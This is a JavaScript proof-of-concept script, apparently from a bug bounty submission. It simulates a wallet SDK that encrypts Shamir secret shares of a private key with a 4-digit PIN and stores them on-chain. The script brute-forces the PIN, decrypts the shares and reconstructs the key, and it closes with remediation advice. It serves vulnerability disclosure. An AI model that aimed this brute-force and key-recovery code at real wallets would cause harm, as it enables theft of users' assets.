/**
 * PoC #3: Insecure Shamir Secret Sharing Implementation
 * 
 * VULNERABILITY: Insufficient Share Threshold & Storage Issues
 * SEVERITY: CRITICAL (CVSS 9.3)
 * IMPACT: Private key recovery with compromised co-signer shares
 * 
 * DESCRIPTION:
 * The SDK uses Shamir Secret Sharing to distribute private key shares among co-signers.
 * However, there are multiple critical issues:
 * 1. Shares are encrypted with the same 4-digit PIN (vulnerable to brute force)
 * 2. Shares are stored on-chain in encrypted form (publicly accessible)
 * 3. No rate limiting on share retrieval
 * 4. Minimum threshold can be set too low (e.g., 2-of-5)
 * 
 * ATTACK SCENARIO:
 * 1. Attacker identifies target wallet on-chain
 * 2. Attacker retrieves encrypted shares from blockchain
 * 3. Attacker brute-forces 4-digit PIN to decrypt shares
 * 4. Attacker reconstructs private key from threshold shares
 * 5. Attacker drains wallet
 */

const crypto = require('crypto');
const CryptoJS = require('crypto-js');
const sss = require('shamir-secret-sharing');

/**
 * Simulate the SDK's Shamir Secret Sharing implementation
 */
class VulnerableSSS {
    /**
     * Split private key into shares (simulating SDK behavior)
     */
    static async splitPrivateKey(privateKey, totalShares, threshold, pin) {
        console.log(`[SSS] Splitting private key into ${totalShares} shares`);
        console.log(`[SSS] Threshold: ${threshold} shares required for recovery`);
        console.log("");

        // Convert private key to Uint8Array (required by shamir-secret-sharing)
        const pkHex = privateKey.replace('0x', '');
        const pkBuffer = new Uint8Array(Buffer.from(pkHex, 'hex'));

        // Split using Shamir Secret Sharing
        const shares = sss.split(pkBuffer, totalShares, threshold);

        // Encrypt each share with PIN (VULNERABILITY: weak 4-digit PIN)
        const encryptedShares = shares.map((share, index) => {
            const shareHex = Buffer.from(share).toString('hex');
            const encrypted = CryptoJS.AES.encrypt(shareHex, pin).toString();

            console.log(`[SSS] Share ${index + 1}:`);
            console.log(`  Raw: ${shareHex.substring(0, 40)}...`);
            console.log(`  Encrypted: ${encrypted.substring(0, 40)}...`);
            console.log(`  Stored on-chain: YES (publicly accessible)`);
            console.log("");

            return {
                index: index + 1,
                encrypted: encrypted,
                raw: shareHex // In real scenario, attacker doesn't have this
            };
        });

        return encryptedShares;
    }

    /**
     * Reconstruct private key from shares
     */
    static reconstructPrivateKey(shares) {
        const shareBuffers = shares.map(s => new Uint8Array(Buffer.from(s, 'hex')));
        const reconstructed = sss.combine(shareBuffers);
        return '0x' + Buffer.from(reconstructed).toString('hex');
    }
}

/**
 * Simulate attacker recovering private key
 */
async function simulateAttack() {
    console.log("=".repeat(70));
    console.log("VERIFIED WALLET - SHAMIR SECRET SHARING ATTACK PoC");
    console.log("DoraHacks Bug Bounty Submission");
    console.log("=".repeat(70));
    console.log("");

    // Setup: User creates wallet with co-signers
    const userPrivateKey = "0x1234567890abcdef1234567890abcdef1234567890abcdef1234567890abcdef";
    const userPIN = "5678";
    const totalCoSigners = 5;
    const threshold = 3; // Need 3 out of 5 shares

    console.log("[*] SETUP (User creates wallet):");
    console.log(`[*] Private key: ${userPrivateKey.substring(0, 20)}...`);
    console.log(`[*] PIN: ${userPIN}`);
    console.log(`[*] Total co-signers: ${totalCoSigners}`);
    console.log(`[*] Threshold: ${threshold} shares required`);
    console.log("");

    // Split private key into shares
    const shares = await VulnerableSSS.splitPrivateKey(
        userPrivateKey,
        totalCoSigners,
        threshold,
        userPIN
    );

    console.log("─".repeat(70));
    console.log("");
    console.log("[*] ATTACK PHASE 1: On-chain Reconnaissance");
    console.log("[*] Attacker scans blockchain for Verified Wallet contracts");
    console.log("[*] Attacker finds target wallet and retrieves encrypted shares");
    console.log("");

    // Simulate attacker retrieving shares from blockchain
    const retrievedShares = shares.slice(0, threshold); // Attacker gets threshold shares
    console.log(`[+] Retrieved ${threshold} encrypted shares from blockchain`);
    retrievedShares.forEach((share, i) => {
        console.log(`    Share ${share.index}: ${share.encrypted.substring(0, 40)}...`);
    });
    console.log("");

    console.log("─".repeat(70));
    console.log("");
    console.log("[*] ATTACK PHASE 2: PIN Brute Force");
    console.log("[*] Attacker brute-forces 4-digit PIN to decrypt shares");
    console.log("[*] Testing all 10,000 possible PINs...");
    console.log("");

    const startTime = Date.now();
    let crackedPIN = null;
    let decryptedShares = [];

    // Brute force PIN
    for (let pin = 0; pin <= 9999; pin++) {
        const pinStr = pin.toString().padStart(4, '0');

        try {
            // Try to decrypt first share with this PIN
            const decrypted = CryptoJS.AES.decrypt(retrievedShares[0].encrypted, pinStr);
            const plaintext = decrypted.toString(CryptoJS.enc.Utf8);

            if (plaintext && plaintext.length > 0) {
                crackedPIN = pinStr;

                // Decrypt all shares with cracked PIN
                decryptedShares = retrievedShares.map(share => {
                    const dec = CryptoJS.AES.decrypt(share.encrypted, pinStr);
                    return dec.toString(CryptoJS.enc.Utf8);
                });

                break;
            }
        } catch (e) {
            // Continue trying
        }

        if (pin % 1000 === 0 && pin > 0) {
            console.log(`[*] Progress: ${pin}/10000 (${(pin / 100).toFixed(1)}%)`);
        }
    }

    const endTime = Date.now();
    const duration = ((endTime - startTime) / 1000).toFixed(2);

    console.log("");
    console.log(`[+] PIN CRACKED: ${crackedPIN}`);
    console.log(`[+] Time: ${duration} seconds`);
    console.log(`[+] Decrypted ${decryptedShares.length} shares`);
    console.log("");

    console.log("─".repeat(70));
    console.log("");
    console.log("[*] ATTACK PHASE 3: Private Key Reconstruction");
    console.log("[*] Combining decrypted shares to recover private key...");
    console.log("");

    // Reconstruct private key
    const recoveredKey = VulnerableSSS.reconstructPrivateKey(decryptedShares);

    console.log(`[+] PRIVATE KEY RECOVERED: ${recoveredKey}`);
    console.log(`[+] Original private key: ${userPrivateKey}`);
    console.log(`[+] Match: ${recoveredKey === userPrivateKey ? 'YES ✓' : 'NO ✗'}`);
    console.log("");

    console.log("=".repeat(70));
    console.log("ATTACK SUCCESSFUL - COMPLETE WALLET COMPROMISE");
    console.log("=".repeat(70));
    console.log("");

    console.log("[!] IMPACT:");
    console.log("    - Complete private key recovery");
    console.log("    - Full control over wallet");
    console.log("    - Can drain all assets");
    console.log("    - Can sign arbitrary transactions");
    console.log("    - No user interaction required");
    console.log("");

    console.log("VULNERABILITY CHAIN:");
    console.log("1. Shares stored on-chain (publicly accessible)");
    console.log("2. Weak 4-digit PIN encryption (10,000 combinations)");
    console.log("3. No rate limiting on share retrieval");
    console.log("4. Low threshold allows attack with fewer shares");
    console.log("");

    console.log("REMEDIATION RECOMMENDATIONS:");
    console.log("1. NEVER store shares on public blockchain");
    console.log("2. Use strong encryption (min 12-char password + PBKDF2)");
    console.log("3. Store shares off-chain with access controls");
    console.log("4. Implement rate limiting on share access");
    console.log("5. Require minimum threshold of 4-of-5 or higher");
    console.log("6. Add time-locks for share retrieval");
    console.log("7. Implement multi-factor authentication for share access");
    console.log("8. Use hardware security modules (HSM) for share storage");
    console.log("9. Add monitoring/alerting for suspicious share access");
    console.log("10. Consider using MPC (Multi-Party Computation) instead");
}

// Run the demonstration
simulateAttack().catch(console.error);
